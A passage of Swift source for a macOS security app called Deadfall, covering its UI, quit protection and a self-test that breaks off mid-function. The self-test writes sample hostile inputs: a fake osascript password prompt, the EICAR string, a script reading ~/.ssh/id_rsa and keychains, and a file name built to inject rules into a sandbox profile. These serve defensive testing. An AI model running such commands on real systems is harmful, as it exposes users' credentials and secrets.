import SwiftUI
import AppKit
import ServiceManagement
import Network
import CryptoKit
import UserNotifications

@main
struct DeadfallApp: App {
    @NSApplicationDelegateAdaptor(AppDelegate.self) private var delegate
    @State private var model: AppModel

    init() {
        if CommandLine.arguments.contains("--selftest") { exit(SelfTest.run()) }
        if CommandLine.arguments.contains("--bench") { exit(SelfTest.bench()) }
        // The installer package's postinstall runs this as you, then runs what it prints as root.
        if CommandLine.arguments.contains("--install-script") {
            if let i = CommandLine.arguments.firstIndex(of: "--app"), i + 1 < CommandLine.arguments.count { Protection.appPath = CommandLine.arguments[i + 1] }
            // Root's copy if there is one. Else only the baits: what trusts or quiets is yours to set in Deadfall, not a file's.
            do { print(try Protection.installScript(Tripwire.inForce ?? Tripwire.saved.baitOnly).joined(separator: "\n")); exit(0) }
            catch { FileHandle.standardError.write(Data((error.localizedDescription + "\n").utf8)); exit(1) }
        }
        _model = State(initialValue: AppModel())
    }

    var body: some Scene {
        Window("Deadfall", id: "main") {
            RootView()
                .environment(model)
                .frame(minWidth: 980, minHeight: 640)
        }
        .windowStyle(.hiddenTitleBar)
        .windowBackgroundDragBehavior(.enabled)
        .defaultSize(width: 1160, height: 780)
        .commands { WelcomeCommand() }

        Window("Welcome to Deadfall", id: "welcome") {
            WelcomeView().environment(model)
        }
        .windowStyle(.hiddenTitleBar)
        .windowResizability(.contentSize)
        .defaultPosition(.center)

        Settings {
            SettingsView().environment(model)
        }

        Window("Themes", id: "themes") {
            ThemesView().printed()
        }
        .windowResizability(.contentSize)

        MenuBarExtra {
            MenuBarPanel().environment(model)
        } label: {
            Image(systemName: model.protection.open.isEmpty ? "scope" : "exclamationmark.triangle.fill")
        }
        .menuBarExtraStyle(.window)
    }
}

final class AppDelegate: NSObject, NSApplicationDelegate, UNUserNotificationCenterDelegate {
    // Closing the window keeps Deadfall watching from the menu bar.
    func applicationShouldTerminateAfterLastWindowClosed(_ sender: NSApplication) -> Bool { false }

    func applicationWillFinishLaunching(_ notification: Notification) {
        Look.applySaved()
        let center = UNUserNotificationCenter.current()
        center.delegate = self
        center.setNotificationCategories([UNNotificationCategory(identifier: "lure", actions: [
            UNNotificationAction(identifier: "harmless", title: "Make it harmless"), UNNotificationAction(identifier: "keep", title: "Keep it")],
            intentIdentifiers: []),
            // A frozen catch: letting it continue asks for your fingerprint or password first, as it does in the window.
            UNNotificationCategory(identifier: "catch", actions: [
                UNNotificationAction(identifier: "end", title: "End it", options: [.destructive]),
                UNNotificationAction(identifier: "continue", title: "Let it continue…")], intentIdentifiers: [])])
        Integrations.shared.watchWakes()
        Updates.shared.start()
    }

    /// With a delegate set, macOS drops every notification that arrives while Deadfall is the active app unless this
    /// says to show it. A caught one's sound is played by Deadfall itself (`Alarm.playSound`), so it has none here.
    func userNotificationCenter(_ center: UNUserNotificationCenter, willPresent notification: UNNotification) async -> UNNotificationPresentationOptions {
        Self.presentation(notification.request.content)
    }
    nonisolated static func presentation(_ c: UNNotificationContent) -> UNNotificationPresentationOptions {
        c.sound == nil ? [.banner, .list] : [.banner, .list, .sound]
    }

    /// The paste guard's buttons, a catch's buttons, and clicks on a disk image's alert, which open the Analyze page.
    func userNotificationCenter(_ center: UNUserNotificationCenter, didReceive response: UNNotificationResponse) async {
        let info = response.notification.request.content.userInfo, action = response.actionIdentifier
        let lure = (info["lure"] as? String).flatMap(UUID.init(uuidString:)), mount = info["mount"] != nil, caught = info["catch"] as? String,
            show = info["show"] as? String
        await MainActor.run {
            guard let model = AppModel.current else { return }
            if let id = caught {
                let p = model.protection
                switch action {
                case "end", "continue":
                    if let i = p.incidents.first(where: { $0.id == id }), p.resolutions[id] == nil {
                        Task { await p.resolve(i, end: action == "end") }
                    }
                default: model.selection = .realtime; NSApp.activate()
                }
            } else if let id = lure {
                switch action {
                case "harmless": model.clipboard.makeHarmless(id)
                case "keep": model.clipboard.keep(id)
                default: model.selection = .realtime; NSApp.activate()
                }
            } else if mount {
                model.selection = .analyze; NSApp.activate()
            } else if let show {
                model.selection = SidebarItem(rawValue: show) ?? .realtime
                NSApp.activate()
            }
        }
    }

    /// One Apple Event (`quit app "Deadfall"`) would close Deadfall cleanly, and nothing would notice. Only Deadfall's
    /// own Quit, the Dock, and logging out, restarting or shutting down may quit it. With the settings lock on,
    /// quitting asks for your fingerprint too. // Limit: a quit that claims a logout reason is believed from any
    /// program on the system volume; the helper keeps protecting either way.
    func applicationShouldTerminate(_ sender: NSApplication) -> NSApplication.TerminateReply {
        if let e = NSAppleEventManager.shared().currentAppleEvent, e.eventID == AEEventID(kAEQuitApplication) {
            let pid = e.attributeDescriptor(forKeyword: AEKeyword(keySenderPIDAttr))?.int32Value ?? 0
            let from = processPath(pid)
            let why = e.paramDescriptor(forKeyword: AEKeyword(kAEQuitReason)) ?? e.attributeDescriptor(forKeyword: AEKeyword(kAEQuitReason))
            if why != nil && from.hasPrefix("/System/") { return .terminateNow }          // logout, restart, shutdown
            guard pid == getpid() || Self.quitters.contains(from) else {
                notify("Deadfall stayed open", "\(from.isEmpty ? "A program" : appName(from)) tried to quit it.")
                return .terminateCancel
            }
        }
        let lock = SettingsLock.shared
        guard lock.locked, !Updates.relaunching else { return .terminateNow }
        Task { sender.reply(toApplicationShouldTerminate: await lock.unlock("quit")) }
        return .terminateLater
    }

    static let quitters: Set<String> = ["/System/Library/CoreServices/Dock.app/Contents/MacOS/Dock",
                                        "/System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow"]
}

enum SidebarItem: String, CaseIterable, Identifiable {
    case overview, scan, realtime, cage, analyze, privacy, startup, browsers, network, hardening, quarantine, database, drill, safety, timeline
    var id: String { rawValue }

    var title: String {
        switch self {
        case .overview: "Overview"
        case .scan: "Scan"
        case .realtime: "Real-time protection"
        case .privacy: "Mic, camera & keys"
        case .cage: "Cage"
        case .analyze: "Analyze"
        case .startup: "Startup items"
        case .browsers: "Browser extensions"
        case .network: "Network exposure"
        case .hardening: "Hardening"
        case .quarantine: "Quarantine"
        case .database: "Threat database"
        case .drill: "Fire drill"
        case .safety: "Safety & recovery"
        case .timeline: "Security timeline"
        }
    }
    var symbol: String {
        switch self {
        case .overview: "shield.lefthalf.filled"
        case .scan: "magnifyingglass"
        case .realtime: "bolt.fill"
        case .privacy: "eye.fill"
        case .cage: "lock.app.dashed"
        case .analyze: "stethoscope"
        case .startup: "power"
        case .browsers: "puzzlepiece.extension.fill"
        case .network: "antenna.radiowaves.left.and.right"
        case .hardening: "lock.fill"
        case .quarantine: "archivebox.fill"
        case .database: "books.vertical.fill"
        case .drill: "flame.fill"
        case .safety: "lifepreserver.fill"
        case .timeline: "clock.arrow.circlepath"
        }
    }
}

@Observable @MainActor
final class AppModel {
    /// The one model, for notification clicks, which arrive at the app delegate.
    static weak var current: AppModel?
    var selection: SidebarItem? = .overview
    let db = ThreatDB()
    let scanner = Scanner()
    let protection = Protection()
    let audits = Audits()
    let safety = SafetyMonitor()
    let quarantine = Quarantine()
    let privacy = Privacy()
    let cage = Cage()
    let miners = MinerWatch()
    let clipboard = ClipboardGuard()
    let drill = Drill()
    let analyzer = Analyzer()
    /// The app on the Analyze page. Setting it starts a fresh analysis.
    var analyzing: URL? { didSet { analyzer.run(analyzing) } }

    /// Daily quick scan and threat-intel update, run while Deadfall is open (it starts at login when allowed).
    var dailyScan = UserDefaults.standard.object(forKey: "dailyScan") as? Bool ?? true {
        didSet { UserDefaults.standard.set(dailyScan, forKey: "dailyScan") }
    }
    var dailyUpdate = UserDefaults.standard.object(forKey: "dailyUpdate") as? Bool ?? true {
        didSet { UserDefaults.standard.set(dailyUpdate, forKey: "dailyUpdate") }
    }
    private(set) var openAtLogin = SMAppService.mainApp.status == .enabled
    func setOpenAtLogin(_ on: Bool) async {
        guard await protection.lock.unlock("change whether it opens at login") else { return }
        if on { try? SMAppService.mainApp.register() } else { try? await SMAppService.mainApp.unregister() }
        openAtLogin = SMAppService.mainApp.status == .enabled
    }
    private var schedule: Timer?

    init() {
        protection.onWalletChange = { [audits] in Task { await audits.checkWallets() } }
        Self.current = self
        Drill.removeFiles()
        Drill.endLeftovers()
        analyzer.watchMounts()
        Task { await audits.refreshAll() }
        audits.watchNetwork()
        safety.start(self)
        schedule = Timer.scheduledTimer(withTimeInterval: 1800, repeats: true) { [weak self] _ in Task { @MainActor in await self?.runSchedule() } }
        Task { try? await Task.sleep(for: .seconds(90)); await runSchedule() }      // after launch settles
        Task { await Telemetry.shared.launch() }
    }

    func runSchedule() async {
        let day: TimeInterval = 86_400
        if dailyScan, !scanner.running, (scanner.last.map { -$0.date.timeIntervalSinceNow > day } ?? true) { scanner.start(.quick) }
        if dailyUpdate, !db.updating, (db.lastUpdated.map { -$0.timeIntervalSinceNow > day } ?? true) { await db.updateAll() }
        await Telemetry.shared.sendCounts()
    }

    func badge(_ item: SidebarItem) -> Int {
        switch item {
        case .scan: scanner.findings.filter { $0.severity >= .medium }.count
            + analyzer.usb.results.filter { $0.findings.contains { $0.severity >= .medium } }.count
        case .realtime: protection.open.count + protection.downloadFindings.count + miners.suspects.count + clipboard.swaps.count + clipboard.lures.count
        case .network: audits.listeners.filter(\.exposed).count
        case .hardening: audits.checks.filter { !$0.passing }.count
        case .startup: audits.startup.filter { !$0.concerns.isEmpty }.count
        case .browsers: audits.browserExtensions.filter { !$0.origin.isEmpty }.count + safety.extensionChanges.count
        case .safety: safety.project.changes.count + (safety.integrityStatus.isEmpty ? 0 : 1)
        case .privacy: privacy.concerns + audits.grants.filter { $0.flag != nil }.count
        case .cage: cage.caught
        default: 0
        }
    }
}

struct WelcomeCommand: Commands {
    @Environment(\.openWindow) private var openWindow
    var body: some Commands {
        CommandGroup(before: .help) { Button("Welcome to Deadfall") { openWindow(id: "welcome") } }
        CommandGroup(after: .appSettings) { Button("Themes…") { openWindow(id: "themes") } }
    }
}

struct RootView: View {
    @Environment(AppModel.self) private var model
    @Environment(\.openWindow) private var openWindow

    var body: some View {
        let item = model.selection ?? .overview
        @Bindable var telemetry = Telemetry.shared
        HStack(spacing: 0) {
            MainMenu().frame(width: 258)
            Group {
                switch item {
                case .overview: OverviewView()
                case .scan: ScanView()
                case .realtime: RealtimeView()
                case .privacy: PrivacyView()
                case .cage: CageView()
                case .analyze: AnalyzeView()
                case .startup: StartupView()
                case .network: NetworkView()
                case .hardening: HardeningView()
                case .quarantine: QuarantineView()
                case .database: DatabaseView()
                case .browsers: BrowserExtensionsView()
                case .drill: DrillView()
                case .safety: SafetyView()
                case .timeline: ActivityView()
                }
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
            .transition(.opacity)
            .id(item)
        }
        .ignoresSafeArea(edges: .top)
        .printed()
        .task { if !UserDefaults.standard.bool(forKey: "welcomed") { openWindow(id: "welcome") } }
        .sheet(item: $telemetry.asking) { CrashOffer(report: $0) }
        .overlay(alignment: .bottomTrailing) { CatchToast() }
    }
}

/// A catch, slid in over the window's corner for a few seconds. Nothing on the page moves, the page you're on stays, and
/// Deadfall doesn't take the screen from what you're doing: it used to jump to Real-time protection and come to the front.
/// The notification carries the catch when the window is closed.
struct CatchToast: View {
    @Environment(AppModel.self) private var model
    @Environment(\.accessibilityReduceMotion) private var reduceMotion

    var body: some View {
        let p = model.protection
        ZStack {
            // Never one of the fire drill's, which lists each catch itself (poll leaves them out), nor one that came while
            // the window was closed. A real catch during a drill still shows.
            if let i = p.toast, -p.toastAt.timeIntervalSinceNow < 8 {
                Card(tone: .alarm, padding: 12) {
                    HStack(alignment: .top, spacing: 10) {
                        IconTile(symbol: i.frozen ? "snowflake" : "exclamationmark.triangle.fill", tone: .alarm, size: 28)
                        VStack(alignment: .leading, spacing: 6) {
                            Text(i.title).font(.headline).lineLimit(2).fixedSize(horizontal: false, vertical: true)
                            Text(i.status(p.resolutions[i.id])).font(.callout).foregroundStyle(Palette.rust)
                            Button(i.frozen && p.resolutions[i.id] == nil ? "Decide" : "Show") { model.selection = .realtime; p.toast = nil }
                                .buttonStyle(.outlined).controlSize(.small)
                        }
                        Spacer(minLength: 0)
                        Button { p.toast = nil } label: { Image(systemName: "xmark").font(.caption.weight(.bold)) }
                            .buttonStyle(.plain).accessibilityLabel("Dismiss")
                    }
                }
                .frame(width: 330)
                .padding(18)
                .transition(reduceMotion ? .opacity : .move(edge: .bottom).combined(with: .opacity))
                .task(id: i.id) {
                    try? await Task.sleep(for: .seconds(8))
                    if p.toast?.id == i.id { p.toast = nil }
                }
            }
        }
        .animation(reduceMotion ? .easeOut(duration: 0.15) : Motion.settle, value: p.toast?.id)
    }
}

/// The main menu: part of the window rather than a system sidebar, printed on the same paper as the page and set
/// off from it by an ink rule. The selected item is a block of ink that slides from item to item.
struct MainMenu: View {
    @Environment(AppModel.self) private var model
    @Environment(\.openWindow) private var openWindow
    @Namespace private var highlight

    static let sections: [(title: String?, items: [SidebarItem])] = [
        (nil, [.overview]),
        ("Protection", [.scan, .realtime, .cage, .analyze, .privacy, .quarantine]),
        ("Mac health", [.safety, .hardening, .startup, .browsers, .network]),
        ("Intelligence", [.timeline, .database, .drill]),
    ]

    var body: some View {
        VStack(alignment: .leading, spacing: 2) {
            HStack(spacing: 10) {
                Image(nsImage: NSApp.applicationIconImage).resizable().frame(width: 36, height: 36)
                    .accessibilityHidden(true)
                Text("Deadfall").font(.display(21)).tracking(-0.4)
                Spacer(minLength: 0)
                Button { openWindow(id: "themes") } label: { Image(systemName: "paintpalette").font(.system(size: 15, weight: .semibold)) }
                    .buttonStyle(.plain).foregroundStyle(Palette.slateInk)
                    .help("Themes").accessibilityLabel("Themes")
            }
            .padding(.horizontal, 8)
            .padding(.top, 46)
            .padding(.bottom, 14)
            .accessibilityElement(children: .combine)
            .accessibilityAddTraits(.isHeader)

            ScrollView(.vertical, showsIndicators: false) {           // scrolls only when the window is short
                VStack(alignment: .leading, spacing: 2) {
                    ForEach(Self.sections, id: \.items) { section in
                        if let title = section.title {
                            Text(title)
                                .font(.system(size: 12, weight: .semibold))
                                .foregroundStyle(.secondary)
                                .padding(.horizontal, 10).padding(.top, 12).padding(.bottom, 4)
                                .accessibilityAddTraits(.isHeader)
                        }
                        ForEach(section.items) { MenuRow(item: $0, highlight: highlight) }
                    }
                }
            }
            .scrollBounceBehavior(.basedOnSize)
            Spacer(minLength: 12)
            StatusCard()
        }
        .padding(.leading, 12)
        .padding(.trailing, 14)
        .padding(.bottom, 16)
        .frame(maxHeight: .infinity, alignment: .top)
        .overlay(alignment: .trailing) { Rectangle().fill(Palette.ink).frame(width: 2) }
    }
}

struct MenuRow: View {
    let item: SidebarItem
    let highlight: Namespace.ID
    @Environment(AppModel.self) private var model
    @Environment(\.accessibilityReduceMotion) private var reduceMotion
    @State private var hovering = false

    var body: some View {
        let selected = (model.selection ?? .overview) == item
        let count = model.badge(item)
        let alarm = item == .realtime && !model.protection.open.isEmpty
        Button {
            withAnimation(reduceMotion ? nil : .snappy(duration: 0.25)) { model.selection = item }
        } label: {
            HStack(spacing: 10) {
                Image(systemName: item.symbol)
                    .font(.system(size: 13, weight: .semibold))
                    .frame(width: 20)
                Text(item.title)
                    .font(.system(size: 14, weight: selected ? .semibold : .medium))
                    .lineLimit(1)
                Spacer(minLength: 4)
                if count > 0 {
                    Text("\(count)")
                        .font(.system(size: 11, weight: .bold)).monospacedDigit()
                        .contentTransition(.numericText(value: Double(count)))
                        .animation(reduceMotion ? nil : .snappy, value: count)
                        .foregroundStyle(alarm ? Palette.paper : selected ? Palette.ink : Palette.paper)
                        .padding(.horizontal, 6).padding(.vertical, 1)
                        .background(alarm ? Palette.rust : selected ? Palette.paper : Palette.ink, in: .rect(cornerRadius: 2))
                }
            }
            .foregroundStyle(selected ? Palette.paper : Palette.ink)
            .padding(.horizontal, 10)
            .padding(.vertical, 6)
            .background {
                if selected {
                    Rectangle().fill(Palette.ink)
                        .matchedGeometryEffect(id: "selection", in: highlight)
                } else if hovering {
                    Rectangle().fill(Palette.paperDeep)
                }
            }
            .contentShape(Rectangle())
        }
        .buttonStyle(.plain)
        .focusEffectDisabled()      // the ink block already marks the selection
        .onHover { hovering = $0 }
        .accessibilityAddTraits(selected ? .isSelected : [])
        .accessibilityLabel(item.title + (count > 0 ? ", \(count) to review" : ""))
    }
}

extension Protection {
    /// How the menu, the menu bar and the overview mark protection at a glance.
    var glance: (symbol: String, tone: Tone) {
        if !open.isEmpty || (state == .on && (warning != nil || monitorMode == .unknown)) {
            return ("exclamationmark.shield.fill", .alarm)
        }
        guard state == .on else { return ("shield.slash.fill", .calm) }
        return (monitorMode == .learning || monitorMode == .alert ? "bell.fill" : "checkmark.shield.fill", .ink)
    }

    var shortStatus: String {
        switch state {
        case .off: return "Protection off"
        case .starting: return "Starting…"
        case .failed: return "Helper stopped"
        case .needsAccess: return "Access required"
        case .on:
            if warning != nil || monitorMode == .unknown { return "Needs attention" }
            if monitorMode == .learning { return "Learning mode" }
            return monitorMode == .alert ? "Alerts only" : "Monitoring"
        }
    }
}

/// Bottom of the menu: protection at a glance, one click to act on it.
struct StatusCard: View {
    @Environment(AppModel.self) private var model

    var body: some View {
        let p = model.protection
        Button {
            model.selection = p.open.isEmpty && p.state != .on ? .overview : .realtime
        } label: {
            HStack(spacing: 10) {
                IconTile(symbol: p.glance.symbol, tone: p.glance.tone, size: 30)
                VStack(alignment: .leading, spacing: 1) {
                    Text(p.open.first?.waiting(short: true) ?? p.shortStatus)
                        .font(.system(size: 13, weight: .semibold))
                        .foregroundStyle(p.glance.tone == .alarm ? Palette.rust : Palette.ink)
                    Text(!p.open.isEmpty ? "Review now" : p.state == .on ? p.monitorMode.label : "Check setup")
                        .font(.system(size: 12)).foregroundStyle(.secondary)
                }
                Spacer(minLength: 0)
            }
            .padding(10)
            .contentShape(Rectangle())
        }
        .buttonStyle(.plain)
        .panel(p.glance.tone == .alarm ? .alarm : .ink, seed: 3)
        .padding(.trailing, 4)
        .accessibilityElement(children: .combine)
    }
}

struct MenuBarPanel: View {
    @Environment(AppModel.self) private var model
    @Environment(\.openWindow) private var openWindow

    var body: some View {
        let p = model.protection
        VStack(alignment: .leading, spacing: 14) {
            HStack(spacing: 12) {
                IconTile(symbol: p.glance.symbol, tone: p.glance.tone, size: 40)
                VStack(alignment: .leading, spacing: 2) {
                    Text(p.open.first?.waiting() ?? p.shortStatus)
                        .font(.display(17)).offRegister(1.5)
                    Text(p.open.first?.title ?? (p.state == .on ? (p.warning ?? p.monitorMode.detail) : "Check real-time protection"))
                        .font(.callout).foregroundStyle(p.open.isEmpty ? Color.secondary : Palette.rust).lineLimit(2)
                }
            }
            if model.scanner.running {
                ProgressView(model.scanner.stats.phase).controlSize(.small)
            }
            VStack(spacing: 8) {
                Button { model.scanner.start(.quick); model.selection = .scan; openWindow(id: "main"); NSApp.activate() } label: {
                    Label("Run quick scan", systemImage: "magnifyingglass").frame(maxWidth: .infinity)
                }
                .buttonStyle(.inked).disabled(model.scanner.running || model.drill.running)
                HStack(spacing: 8) {
                    Button("Open Deadfall") { openWindow(id: "main"); NSApp.activate() }.frame(maxWidth: .infinity)
                    Button("Quit") { NSApp.terminate(nil) }
                }
                .buttonStyle(.outlined)
            }
        }
        .padding(16)
        .frame(width: 290, alignment: .leading)
        .printed()
    }
}

// MARK: - Self-test: `Deadfall.app/Contents/MacOS/Deadfall --selftest`, timing: `--bench [quick|full|PATH]`

enum SelfTest {
    static func bench() -> Int32 {
        let arg = CommandLine.arguments.drop { $0 != "--bench" }.dropFirst().first ?? "quick"
        let roots = arg == "full" ? Scanner.Kind.full.roots : arg == "quick" ? Scanner.Kind.quick.roots : [URL(fileURLWithPath: arg)]
        let sem = DispatchSemaphore(value: 0)
        var result: (findings: [Finding], stats: ScanStats)!
        let t = Date()
        Task.detached { result = await Engine.scan(roots, deepApps: arg != "quick", clamAV: false, cancel: Engine.Cancel()) { _ in }; sem.signal() }
        sem.wait()
        let s = result.stats
        print(String(format: "%.2fs", Date().timeIntervalSince(t)),
              "walked \(s.seen), candidates \(s.candidates), hashed \(s.hashed), rule-scanned \(s.scanned), remembered \(s.remembered), cloud-only \(s.cloud), findings \(result.findings.count)",
              "db \(Store.shared.diskSize / 1024) KB for \(Store.shared.fileCount) files")
        for f in result.findings { print("  [\(f.severity.label)] \(f.engine): \(f.name) — \(f.path)") }
        return 0
    }

    static func run() -> Int32 {
        var failures: [String] = []
        func check(_ ok: Bool, _ what: String) { if !ok { failures.append(what) } }

        defer { try? FileManager.default.removeItem(at: Paths.support) }
        ThreatDB.installHeuristics()
        let dir = FileManager.default.temporaryDirectory.appending(path: "deadfall-selftest-\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let stealer = dir.appending(path: "update.sh"), clean = dir.appending(path: "hello.sh")
        let known = dir.appending(path: "payload.bin"), eicar = dir.appending(path: "Music/eicar.com")      // a Music folder that isn't yours
        try? FileManager.default.createDirectory(at: eicar.deletingLastPathComponent(), withIntermediateDirectories: true)
        try? "osascript -e 'display dialog \"macOS needs your password\" default answer \"\" with hidden answer'\n".write(to: stealer, atomically: true, encoding: .utf8)
        try? "echo hello\n".write(to: clean, atomically: true, encoding: .utf8)
        try? Data([0xCF, 0xFA, 0xED, 0xFE] + Array("deadfall-selftest-\(UUID())".utf8)).write(to: known)
        chmod(known.path, 0o755)
        try? Data(#"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"#.utf8).write(to: eicar)
        // A name with a newline can't go on the rule scanners' list, so it's never marked as checked by them.
        let oddName = dir.appending(path: "odd\nname.sh")
        try? Data("#!/bin/sh\necho deadfall-selftest-newline-\(UUID())\n".utf8).write(to: oddName)
        if let h = sha256(of: known) { Store.shared.addHashes([(h, "SelfTest.Known")], source: "SelfTest") }
        defer { Store.shared.deleteHashes(source: "SelfTest"); Store.shared.forgetTree(Engine.rootPath(dir)) }
        // A file dated 1677, the earliest time APFS keeps (any program can set it, a tar can carry it); and an unsigned app,
        // whose signature is checked by whichever walker takes it from the queue.
        let ancient = dir.appending(path: "old.sh")
        try? "echo old\n".write(to: ancient, atomically: true, encoding: .utf8)
        var past = [timespec(tv_sec: -11_676_096_000, tv_nsec: 0), timespec(tv_sec: -11_676_096_000, tv_nsec: 0)]
        utimensat(AT_FDCWD, ancient.path, &past, 0)
        let unsignedApp = dir.appending(path: "X.app/Contents")
        try? FileManager.default.createDirectory(at: unsignedApp.appending(path: "MacOS"), withIntermediateDirectories: true)
        try? (["CFBundleIdentifier": "local.selftest.x", "CFBundleExecutable": "x"] as NSDictionary).write(to: unsignedApp.appending(path: "Info.plist"))
        try? "#!/bin/sh\necho x\n".write(to: unsignedApp.appending(path: "MacOS/x"), atomically: true, encoding: .utf8)
        chmod(unsignedApp.appending(path: "MacOS/x").path, 0o755)

        let sem = DispatchSemaphore(value: 0)
        var first: [Finding] = [], second = ScanStats(), kept = ScanStats(), keptFound: [Finding] = [], vt: VirusTotal.Report?
        let fakeSha = String(repeating: "ab", count: 32)
        Store.shared.saveVT(Data(hex: fakeSha)!, flagged: 3, total: 70, detail: #"[["Bitdefender","Trojan.Test"]]"#)
        defer { Store.shared.exec("DELETE FROM vt WHERE sha=X'\(fakeSha)'") }
        Task.detached {
            first = await Engine.scan([dir], deepApps: true, clamAV: false, cancel: Engine.Cancel()) { _ in }.findings
            second = await Engine.scan([dir], deepApps: true, clamAV: false, cancel: Engine.Cancel()) { _ in }.stats
            (keptFound, kept) = await Engine.scan([dir], deepApps: true, clamAV: false, cancel: Engine.Cancel(), watched: [Engine.rootPath(dir) + "/"]) { _ in }
            vt = try? await VirusTotal.lookup(fakeSha)
            sem.signal()
        }
        sem.wait()
        let byFile = Dictionary(grouping: first, by: \.fileName)
        check(byFile["update.sh"]?.contains { $0.name.contains("FakePasswordPrompt") } == true, "heuristic rule flags fake password prompt")
        check(byFile["payload.bin"]?.contains { $0.engine == "SelfTest" && $0.severity == .critical } == true, "hash database match")
        check(byFile["eicar.com"]?.isEmpty == false, "EICAR test file detected, in a folder named Music that isn't your music library")
        check(byFile["hello.sh"] == nil, "clean script not flagged")
        let ruleHits = Set(first.filter { $0.engine.contains("Deadfall") || $0.engine.contains("YARA") || $0.engine.contains("XProtect") }.map(\.path)).count
        let ruleVersion = ThreatDB.compiledRules()?.version ?? 0
        let oddCleared = sha256(of: oddName).flatMap { Data(hex: $0) }.map { Store.shared.clearedHashes(rules: ruleVersion).contains($0) }
        check(ruleVersion == 0 || oddCleared == false, "a file whose name the rule scanners' list can't hold isn't marked as checked by them")
        check(second.hashed == 0 && second.scanned == ruleHits && second.coverage.missedYARA == (ruleVersion == 0 ? 0 : 1),
              "rescan reports unread files separately from successful rule checks (hashed \(second.hashed), scanned \(second.scanned) of \(ruleHits) flagged)")
        check(ruleVersion == 0 || (kept.scanned == 0 && (kept.coverage.guarded ?? 0) >= ruleHits && kept.coverage.missedYARA == 0 && !kept.coverage.incomplete
                                   && kept.coverage.notes.contains { $0.contains("you guard") } && keptFound.contains { $0.engine == "SelfTest" }),
              "files in a guarded place aren't handed to YARA, which the helper would freeze, but Deadfall still checks their fingerprints (\(kept.scanned) handed over, \(kept.coverage.notes))")
        let guardArg = #"{"root":"/Users/u/Taxes/","label":"Taxes"}"#
        check(Tripwire.watched(["helper", "--uid", "501", "--decoy", "/Users/u/.aws/credentials", "--guard", guardArg, "--trust", "{}"]) == ["/Users/u/.aws/credentials", "/Users/u/Taxes/"]
              && Tripwire.watched([]).isEmpty
              && ["", "/System/Volumes/Data", "/Volumes/Clone"].allSatisfy { Tripwire.covers($0 + "/Users/u/Taxes/a.pdf", ["/Users/u/Taxes/"], home: "/Users/u/") }
              && !Tripwire.covers("/Users/u/Taxes2/a.pdf", ["/Users/u/Taxes/"], home: "/Users/u/") && !Tripwire.covers("/Users/u/Taxes/a.pdf", [], home: "/Users/u/")
              && !Tripwire.covers("/Users/u/a/Users/u/Taxes/a.pdf", ["/Users/u/Taxes/"], home: "/Users/u/"), "the helper's decoys and guarded places are read from what root installed it with")
        check(second.remembered >= 3, "rescan remembers every file")
        check(Store.shared.files(in: Store.shared.dirID(Engine.rootPath(dir)))["old.sh"] != nil && second.hashed == 0,
              "a file dated before 1677 is scanned and remembered, not a crash")
        check(byFile["X.app"]?.map(\.name) == [Engine.unsignedApp(.unsigned)], "an app's signature is checked by whichever walker takes it from the queue")
        // A deadline for YARA (-a) holds for its whole list, not each file: past it the rest of a long scan went unread,
        // sometimes passed as clean.
        let cutShort = Engine.ruleScan(ShellResult(status: 1, out: "custom:R /a\ncustom:R /b", err: ""), paths: ["/a", "/b"], stopped: false)
        check(!Engine.yaraFlags.contains { $0 == "-a" || $0.hasPrefix("--timeout") } && cutShort.found.map(\.path) == ["/a"] && cutShort.unread == ["/a", "/b"],
              "YARA runs with no deadline, and a scan cut short keeps the hits it printed in full but marks nothing checked")
        check(Engine.rootPath(URL(fileURLWithPath: "/tmp")) == "/private/tmp", "a scan root that is a link, as /tmp is, is walked where it points")
        check(!Engine.missed(Int32(FTS_DNR), errno: EPERM, owner: 0) && !Engine.missed(Int32(FTS_DNR), errno: EACCES, owner: 0)
              && !Engine.missed(Int32(FTS_NS), errno: ENOENT, owner: getuid()) && !Engine.missed(Int32(FTS_ERR), errno: ENOTDIR, owner: getuid())
              && Engine.missed(Int32(FTS_DNR), errno: EPERM, owner: getuid()) && Engine.missed(Int32(FTS_ERR), errno: EIO, owner: getuid())
              && !Engine.missed(Int32(FTS_ERR), errno: EACCES, owner: 0) && Engine.missed(Int32(FTS_ERR), errno: EACCES, owner: getuid()),
              "a full scan isn't incomplete for macOS's root-only folders or what vanished mid-scan; it is for a folder of yours it couldn't open")
        check(Engine.teamRequirement("ABCDE12345") != nil && Engine.teamRequirement("ABCDE1234\"") == nil && Engine.teamRequirement("") == nil,
              "other builds count as Deadfall only by the same developer team, and a team is never pasted into the requirement unchecked")
        check(vt?.flagged == 3 && vt?.verdicts.first?.result == "Trojan.Test", "VirusTotal answer served from cache, no API call")
        check(Engine.classify("photo.jpg", size: 10, mode: 0o644, inLaunchFolder: false) == .no, "images are not inspected")
        check(Engine.classify("run.command", size: 10, mode: 0o644, inLaunchFolder: false) == .yes, "scripts are inspected")
        check(Engine.classify("tool", size: 10, mode: 0o755, inLaunchFolder: false) == .magic, "extensionless executables get a magic check")
        check(Engine.classify("notes", size: 10, mode: 0o644, inLaunchFolder: false) == .no, "extensionless data files are skipped")
        let live = Scanner.livePrograms(outside: Scanner.Kind.quick.roots).map(\.path)
        check(live.contains(Bundle.main.executablePath ?? "-") || Bundle.main.bundlePath.hasPrefix("/Applications/"),
              "quick scan includes running programs outside its folders")
        check(!live.contains { $0.hasPrefix("/System/") || $0.hasPrefix("/usr/libexec/") }, "sealed system programs are left out")
        check(appName("/Applications/zoom.us.app/Contents/MacOS/zoom.us") == "zoom.us" && appName("/usr/local/bin/tool") == "tool",
              "process names come from the app bundle")
        _ = (Privacy.microphonePIDs(), Privacy.camerasInUse(), Privacy.keyboardTapPIDs())     // must not crash without permissions
        // The cage: a script whose name tries to break out of the profile must still be walled in.
        let secret = Paths.home.appending(path: "Library/Caches/deadfall-cage-selftest-\(UUID().uuidString)")
        try? "real".write(to: secret, atomically: true, encoding: .utf8)
        let script = dir.appending(path: #"evil") (allow default) (".sh"#)
        try? """
        R="$HOME/result"
        cat '\(secret.path)' >/dev/null 2>&1 && echo LEAK >> "$R"
        cat "$HOME/.ssh/id_rsa" >/dev/null 2>&1 && echo TRASH >> "$R"
        /usr/bin/security list-keychains >/dev/null 2>&1 && echo KEYCHAIN >> "$R"
        echo DONE >> "$R"
        """.write(to: script, atomically: true, encoding: .utf8)
